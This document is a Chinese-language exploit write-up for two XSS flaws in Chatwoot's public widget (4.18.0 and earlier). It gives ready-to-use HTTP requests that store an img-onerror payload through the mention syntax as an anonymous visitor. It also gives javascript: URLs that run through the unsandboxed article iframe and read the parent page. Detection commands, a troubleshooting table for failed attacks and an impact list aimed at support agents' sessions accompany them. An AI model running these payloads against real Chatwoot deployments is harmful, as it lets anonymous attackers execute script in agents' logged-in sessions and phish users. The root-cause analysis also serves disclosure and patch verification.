# Chatwoot 4.18.0 公开 widget：mention label 未转义存储型 XSS + article link 直入 iframe src

> 目标：任意暴露公开帮助中心 widget 的 Chatwoot ≤ 4.18.0（4.19.1 修复）。
> 前置：仅需目标站点公开的 `website_token`（嵌在任意客户站的 widget 脚本里），无需注册/登录。

## 0. 结论与成因

**A. 存储型（客服端）**
`app/javascript/shared/helpers/markdownIt/link.js` 的 mention 规则直接把 label 内容拼进 HTML：

```js
return `<span class="prosemirror-mention-node">${tokens[idx].content}</span>`;
```

markdown-it 虽然 `html:false`，但这条自定义 rule 输出的是原始 HTML token，**绕过了全局转义**；服务端不剥离 HTML、原样存库；前端 `DOMPurify.sanitize` 放行 `img` + `onerror`。4.19.1 改为：

```js
return `<span class="prosemirror-mention-node">${md.utils.escapeHtml(tokens[idx].content)}</span>`;
```

**B. DOM 型（iframe）**
`ArticleViewer.vue` 把 hash 路由参数直接传给 iframe：

```js
// ArticleViewer-*.js
c(o, { url: e.$route.query.link }, null, 8, ["url"]);
// IframeLoader-*.js — iframe 无 sandbox
d("iframe", { ... src: t.url ... });
```

页面响应头无 `Content-Security-Policy`、无 `X-Frame-Options`，则 `link=javascript:...` 在站点源执行。

## 1. 判定是否受影响

```bash
# 取页面与匿名会话（token 每次页面生成）
curl -s 'https://<TARGET>/widget?website_token=<WT>' -o widget.html
grep -o "window.authToken='[^']*'" widget.html

# 线上 bundle 判据：含未转义模板串 = 有缺陷版本
curl -s 'https://<TARGET>/vite/assets/vue-dompurify-html-<hash>.js' | grep -o 'prosemirror-mention-node[^`]*'
```

源码判据（能拿到源码时）：`link.js` 里是 `${tokens[idx].content}` → 未修复；是 `${md.utils.escapeHtml(...)}` → 已修复。

## 2. 投递 mention 载荷（A 型）

```http
POST /api/v1/widget/messages?website_token=<WT> HTTP/1.1
Host: <TARGET>
X-Auth-Token: <window.authToken>
Content-Type: application/json

{"content":"MENTION [@<img src=x onerror=alert(\"xss\")>](mention://user/1/a) END"}
```

预期：`200`，返回 `{"id":<n>,...}`。回读：

```http
GET /api/v1/widget/messages?website_token=<WT>
X-Auth-Token: <window.authToken>
```

预期：`content` 原样返回，尖括号未被实体化：

```
MENTION [@<img src=x onerror=alert("xss")>](mention://user/1/a) END
```

**阴性对照（必须做，否则会误判）**：同一入口投非 mention 形态：

```
XSS_TEST <img src=x onerror=alert("xss")>
```

渲染结果为文本 `&lt;img ...&gt;` —— 说明是 mention 专属规则绕过，不是全局不过滤。

## 3. 渲染侧判据（为什么能执行）

链路：`MessageFormatter` → `markdownIt`（`html:false` + 自定义 mention rule）→ `DOMPurify.sanitize` → `innerHTML`。

本地复现（同版本源码 + markdown-it + DOMPurify + headless Chromium）：

```html
<span class="prosemirror-mention-node">@<img src="/x" onerror="alert(1)"></span>
```

关键点：DOMPurify **保留 `onerror` 属性**（默认允许 `img`，事件属性不在默认剥离集）。客服/坐席打开该会话即触发，无需点击。

## 4. 同源脚本执行原语（B 型，article 路由）

```bash
# 直连访问：脚本在站点源执行并写父窗口
URL='https://<TARGET>/widget?website_token=<WT>#/article?link=javascript%3Aparent.__m%3D1'
```

浏览器打开后检查 `window.__m === 1`。跨源场景（攻击者页面 iframe 嵌入该 widget URL）用第二条载荷读取父文档，证明同源：

```js
javascript:parent.__r = parent.document.title+'|'+location.origin+'|'+document.domain
```

实测返回值形如 `"Chatwoot|null|support.<域>"` —— `null` 是 `location.origin`（iframe 内 javascript: 文档无 origin），但 `parent.document.title` / `document.domain` 读成功即证明同源。

阴性对照：
- 不带 `link` → 页面 0 个 iframe；
- `link=about:blank` → iframe 存在但无任何执行标记；
- `link=data:text/html,<script>...</script>` → 脚本在 **opaque origin** 执行，无法访问父窗口（只可作钓鱼/点击劫持）。

## 5. 失败原因排查

| 现象 | 原因 |
|---|---|
| POST 401/403 | authToken 过期或与 website_token 不匹配，重取页面内 token |
| 落库但有尖括号、渲染成文本 | 已 4.19.1 或有 escapeHtml 补丁；或载荷不是完整 mention 语法 |
| 消息面板无反应 | mention 目标 user id 不存在时部分版本直接转文本；换成存在的 agent/user id |
| A 型不弹窗 | 渲染侧是打过补丁的私有构建，或 CSP 限制 |
| B 型 iframe 白屏/不执行 | 页面加 `sandbox` 或 CSP `frame-src`/`script-src` |
| 跨源嵌入无反应 | 目标返回 `X-Frame-Options`（实测目标无） |

## 6. 影响

- A 型：任何匿名访客向客服队列投递持久化脚本，坐席打开会话即在其登录态下执行 → 可读/操作该 Chatwoot 源下会话数据、发起带 CSRF token 的操作。
- B 型：一条可分享链接即构成同站脚本执行（`javascript:` 在站点源），可作为「同站 XSS 环节」去衔接跨域配置缺陷；另可把 `link` 指向任意外部 https 站点（iframe 以本域 Referer 加载）或 `data:` URL 做钓鱼/点击劫持。
- 未取得服务器/数据库权限；本条仅是客户端脚本执行原语。
